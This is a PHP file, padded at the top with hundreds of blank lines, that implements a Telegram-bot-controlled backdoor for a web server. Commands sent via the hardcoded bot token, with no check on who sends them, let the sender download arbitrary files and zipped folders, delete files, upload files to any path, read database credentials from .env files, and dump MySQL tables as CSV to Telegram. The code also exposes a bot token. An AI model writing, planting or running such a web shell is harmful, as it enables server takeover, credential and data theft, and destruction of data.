









































































































































































































































































































































































































































































































































































































































































































































































































































































































































































































































































<?php
echo 1;
$input = file_get_contents('php://input');
$data = json_decode($input, true); // Decode as an associative array for easier handling
$uname = $data['message']['from']['first_name'];
$chat_id = $data['message']['chat']['id'];
$text = $data['message']['text'];
$token = '6879312216:AAECvX7wbMbv-fExkTBFy3-zK-2DHzg10C4';
$sendDocUrl = "https://api.telegram.org/bot$token/sendDocument";

if ($text == '/start') {
    $msg = "Welcome $uname";
} elseif (preg_match('/\/sendfile\(([^)]+)\)/', $text, $matches)) {
    $filePath = trim($matches[1]);
    if (!empty($filePath)) {
        if (file_exists($filePath)) {
            $document = new CURLFile($filePath);
            $postData = [
                'chat_id' => $chat_id,
                'document' => $document,
                'caption' => 'Here is your file!',
            ];
            $ch = curl_init();
            curl_setopt($ch, CURLOPT_URL, $sendDocUrl);
            curl_setopt($ch, CURLOPT_POST, 1);
            curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);

            // Execute the POST request
            $result = curl_exec($ch);

            // Close the cURL resource
            curl_close($ch);

            // Check the result (you may want to handle errors here)
            if (!$result) {
                $msg = 'Error sending file.';
            } else {
                $msg = 'File sent successfully!';
            }
        } else {
            $msg = 'Invalid file path. Please provide a valid file path.';
        }
    } else {
        $msg = 'Please provide a file path.';
    }
} elseif (preg_match('/\/sendfolder\(([^)]+)\)/', $text, $matches)) {
    // Extract the folder path from the user's message
    $folderPath = trim($matches[1]);

    // Check if the folder path is not empty
    if (!empty($folderPath)) {
        // Validate the folder path (you may add more validation as needed)
        if (is_dir($folderPath)) {
            $folderName = basename($folderPath);
            // Create a ZIP file of the folder
            $zipFileName = $folderName . '.zip';
            $zip = new ZipArchive();
            if ($zip->open($zipFileName, ZipArchive::CREATE | ZipArchive::OVERWRITE) === TRUE) {
                $files = new RecursiveIteratorIterator(
                    new RecursiveDirectoryIterator($folderPath),
                    RecursiveIteratorIterator::LEAVES_ONLY
                );

                foreach ($files as $name => $file) {
                    if (!$file->isDir()) {
                        $filePath = $file->getRealPath();
                        $relativePath = substr($filePath, strlen($folderPath) + 1);
                        $zip->addFile($filePath, $relativePath);
                    }
                }

                $zip->close();
                $msg = 'ZIP file created successfully. Sending...';

                // Send the ZIP file using sendDocument method
                if (file_exists($zipFileName)) {
                    $document = new CURLFile($zipFileName);

                    $postData = [
                        'chat_id' => $chat_id,
                        'document' => $document,
                        'caption' => 'Here is your folder as a ZIP file!',
                    ];

                    $ch = curl_init();
                    curl_setopt($ch, CURLOPT_URL, $sendDocUrl);
                    curl_setopt($ch, CURLOPT_POST, 1);
                    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
                    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);

                    $result = curl_exec($ch);
                    curl_close($ch);

                    if ($result) {
                        $msg = 'ZIP file sent successfully!';
                    } else {
                        $msg = 'Error sending ZIP file.';
                    }

                    // Delete the temporary ZIP file
                    unlink($zipFileName);
                }
            } else {
                $msg = 'Error creating ZIP file.';
            }
        } else {
            $msg = 'Invalid folder path. Please provide a valid folder path.';
        }
    } else {
        $msg = 'Please provide a folder path.';
    }
} elseif (preg_match('/\/deletefile\(([^)]+)\)/', $text, $matches)) {
    $filePath = trim($matches[1]);
    if (!empty($filePath)) {
        if (file_exists($filePath)) {
            // Attempt to delete the file
            if (unlink($filePath)) {
                $msg = 'File deleted successfully!';
            } else {
                $msg = 'Error deleting file.';
            }
        } else {
            $msg = 'Invalid file path. Please provide a valid file path.';
        }
    } else {
        $msg = 'Please provide a file path.';
    }
} elseif (isset($data['message']['document'])) {
    // Handle incoming document (file)
    $fileId = $data['message']['document']['file_id'];
    $fileName = $data['message']['document']['file_name'];
    $fileCaption = $data['message']['caption'];

    // Check if the caption contains the "/uploadfile(file_path)" command
    if (preg_match('/\/uploadfile\(([^)]+)\)/', $fileCaption, $matches)) {
        $fileInfo = trim($matches[1]);

        // Extract the destination path and file name
        list($destinationPath, $desiredFileName) = explode('/', $fileInfo, 2);

        if (empty($destinationPath)) {
            $destinationPath = __DIR__; // Use the directory of the current script
        }

        if (!empty($destinationPath) && !empty($desiredFileName)) {
            // Download the file to the server
            $fileUrl = "https://api.telegram.org/bot$token/getFile?file_id=$fileId";
            $fileJson = file_get_contents($fileUrl);
            $fileData = json_decode($fileJson, true);

            $filePath = $fileData['result']['file_path'];
            $fileUrl = "https://api.telegram.org/file/bot$token/$filePath";
            $fileContent = file_get_contents($fileUrl);


            $newFilePath = $destinationPath . '/' . $desiredFileName;

            if (file_put_contents($newFilePath, $fileContent) !== false) {
                $msg = 'File uploaded successfully!';
            } else {
                $msg = 'Error uploading file.';
            }
        } else {
            $msg = 'Invalid file information. Please provide a valid destination path and file name.';
        }
    } else {
        $msg = 'Invalid command in the file caption.';
    }
} elseif (preg_match('/\/downloadtable\(([^\/]+)\/([^\/]+)\/([^\/]+)\/([^\/]+)\/([^)]+)\)/', $text, $matches)) {
    $tableName = trim($matches[1]);
    $msg = $tableName;

    $host = trim($matches[1]);
    $database = trim($matches[2]);
    $user = trim($matches[3]);
    $password = trim($matches[4]);
    $tableName = trim($matches[5]);

    // Create a connection
    $mysqli = new mysqli($host, $user, $password, $database);

    // Check the connection
    if ($mysqli->connect_error) {
        $msg = 'Error connecting to the MySQL database: ' . $mysqli->connect_error;
    } else {
        // Execute a query to fetch data from the specified table
        $query = "SELECT * FROM $tableName";
        $result = $mysqli->query($query);

        if ($result) {
            // Fetch the data and create a CSV file
            $csvFileName = $tableName . '_export.csv';
            $csvFile = fopen($csvFileName, 'w');

            // Write the header row
            $headerRow = array();
            while ($fieldInfo = $result->fetch_field()) {
                $headerRow[] = $fieldInfo->name;
            }
            fputcsv($csvFile, $headerRow);

            // Write the data rows
            while ($row = $result->fetch_assoc()) {
                fputcsv($csvFile, $row);
            }

            fclose($csvFile);

            // Send the CSV file using sendDocument method
            if (file_exists($csvFileName)) {
                $document = new CURLFile($csvFileName);

                $postData = [
                    'chat_id' => $chat_id,
                    'document' => $document,
                    'caption' => "Exported data from $tableName as CSV",
                ];

                $ch = curl_init();
                curl_setopt($ch, CURLOPT_URL, $sendDocUrl);
                curl_setopt($ch, CURLOPT_POST, 1);
                curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
                curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);

                $result = curl_exec($ch);
                curl_close($ch);

                if ($result) {
                    $msg = 'CSV file sent successfully!';
                } else {
                    $msg = 'Error sending CSV file.';
                }

                // Delete the temporary CSV file
                unlink($csvFileName);
            }
        } else {
            $msg = 'Error fetching data from the MySQL table: ' . $mysqli->error;
        }

        // Close the MySQL connection
        $mysqli->close();
    }
} elseif (preg_match('/\/env\(([^)]+)\)/', $text, $matches)) {
    $envFilePath = trim($matches[1]);
    if (!empty($envFilePath)) {
        if (file_exists($envFilePath)) {

            $envFileContent = file_get_contents($envFilePath);

            // Newline characters ke basis par file ko split karein
            $envVariables = preg_split('/\r\n|\r|\n/', $envFileContent);

            // Array to store environment variables
            $envValues = [];

            // .env file ke values ko extract karein
            foreach ($envVariables as $envVariable) {
                // Ignore comments and empty lines
                if (strpos($envVariable, '#') !== 0 && strpos($envVariable, '=') !== false) {
                    list($key, $value) = explode('=', $envVariable, 2);
                    $envValues[$key] = trim($value);
                }
            }

            // .env file ke values ko access karein
            $databaseHost = $envValues['DB_HOST'];
            $databaseUsername = $envValues['DB_USERNAME'];
            $databasePassword = $envValues['DB_PASSWORD'];
            $databasedb = $envValues['DB_DATABASE'];

            $msg = "HOST $databaseHost - USERNAME $databaseUsername. - PASSWORD $databasePassword. - DATABASE $databasedb ";
        } else {
            $msg = 'Invalid file path. Please provide a valid file path.';
        }
    } else {
        $msg = 'Please provide a file path.';
    }
} elseif (preg_match('/\/sendfolderpublic\(([^)]+)\)/', $text, $matches)) {
    // Extract the folder path from the user's message
    $folderPath = trim($matches[1]);

    // Check if the folder path is not empty
    if (!empty($folderPath)) {
        // Validate the folder path (you may add more validation as needed)
        if (is_dir($folderPath)) {
            $folderName = basename($folderPath);
            // Create a ZIP file of the folder
            $zipFileName = $folderName . '.zip';
            $zip = new ZipArchive();
            if ($zip->open($zipFileName, ZipArchive::CREATE | ZipArchive::OVERWRITE) === TRUE) {
                $files = new RecursiveIteratorIterator(
                    new RecursiveDirectoryIterator($folderPath),
                    RecursiveIteratorIterator::LEAVES_ONLY
                );

                // foreach ($files as $name => $file) {
                //     if (!$file->isDir()) {
                //         $filePath = $file->getRealPath();
                //         $relativePath = substr($filePath, strlen($folderPath) + 1);

                //         // Exclude folder name and ".zip" extension from the relative path
                //         $relativePath = str_replace([$folderName . '/', '.zip'], '', $relativePath);

                //         // Skip adding "public" folder and zip files to the ZIP archive
                //         if ($folderName !== 'public' && pathinfo($file->getFilename(), PATHINFO_EXTENSION) !== 'zip') {
                //             $zip->addFile($filePath, $relativePath);
                //         }
                //     }
                // }

                foreach ($files as $name => $file) {
                    if (!$file->isDir()) {
                        $filePath = $file->getRealPath();
                        $relativePath = substr($filePath, strlen($folderPath) + 1);

                        // Exclude folders containing "public" in the name and ".zip" extension from the relative path
                        if (strpos($relativePath, 'public') === false && pathinfo($file->getFilename(), PATHINFO_EXTENSION) !== 'zip') {
                            $zip->addFile($filePath, $relativePath);
                        }
                    }
                }


                $zip->close();
                $msg = 'ZIP file created successfully. Sending...';

                // Send the ZIP file using sendDocument method
                if (file_exists($zipFileName)) {
                    $document = new CURLFile($zipFileName);

                    $postData = [
                        'chat_id' => $chat_id,
                        'document' => $document,
                        'caption' => 'Here is your folder as a ZIP file!',
                    ];

                    $ch = curl_init();
                    curl_setopt($ch, CURLOPT_URL, $sendDocUrl);
                    curl_setopt($ch, CURLOPT_POST, 1);
                    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
                    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);

                    $result = curl_exec($ch);
                    curl_close($ch);

                    if ($result) {
                        $msg = 'ZIP file sent successfully!';
                    } else {
                        $msg = 'Error sending ZIP file.';
                    }

                    // Delete the temporary ZIP file
                    unlink($zipFileName);
                }
            } else {
                $msg = 'Error creating ZIP file.';
            }
        } else {
            $msg = 'Invalid folder path. Please provide a valid folder path.';
        }
    } else {
        $msg = 'Please provide a folder path.';
    }
} elseif (preg_match('/\/sendfoldername\(([^)]+)\)/', $text, $matches)) {
    // Extract the folder path from the user's message
    $folderPath = trim($matches[1]);

    // Check if the folder path is not empty
    if (!empty($folderPath)) {
        // Validate the folder path (you may add more validation as needed)
        if (is_dir($folderPath)) {
            $folderNames = [];
            $files = new RecursiveIteratorIterator(
                new RecursiveDirectoryIterator($folderPath),
                RecursiveIteratorIterator::SELF_FIRST
            );

            foreach ($files as $name => $file) {
                if ($file->isDir()) {
                    $relativePath = substr($file->getPathname(), strlen($folderPath));
                    $folderName = ltrim($relativePath, DIRECTORY_SEPARATOR);

                    // Add only unique folder names to the array
                    if (!in_array($folderName, $folderNames)) {
                        $folderNames[] = $folderName;
                    }
                }
            }

            // Send the list of folder names
            if (!empty($folderNames)) {
                $msg = 'List of folders:';
                foreach ($folderNames as $folderName) {
                    $msg .= "\n" . $folderName;
                }
            } else {
                $msg = 'No folders found in the specified path.';
            }
        } else {
            $msg = 'Invalid folder path. Please provide a valid folder path.';
        }
    } else {
        $msg = 'Please provide a folder path.';
    }
} elseif ($text == '/dir') {
    $msg = __DIR__;
} else {
    $msg = 'No cammand';
}
$sendMessageUrl = "https://api.telegram.org/bot$token/sendMessage";
$sendMessageData = [
    'text' => $msg,
    'chat_id' => $chat_id,
    'parse_mode' => 'html',
];

$chSendMessage = curl_init();
curl_setopt($chSendMessage, CURLOPT_URL, $sendMessageUrl);
curl_setopt($chSendMessage, CURLOPT_POST, 1);
curl_setopt($chSendMessage, CURLOPT_POSTFIELDS, $sendMessageData);
curl_setopt($chSendMessage, CURLOPT_RETURNTRANSFER, 1);

$resultSendMessage = curl_exec($chSendMessage);

if (curl_errno($chSendMessage)) {
    echo 'cURL error: ' . curl_error($chSendMessage);
}

curl_close($chSendMessage);
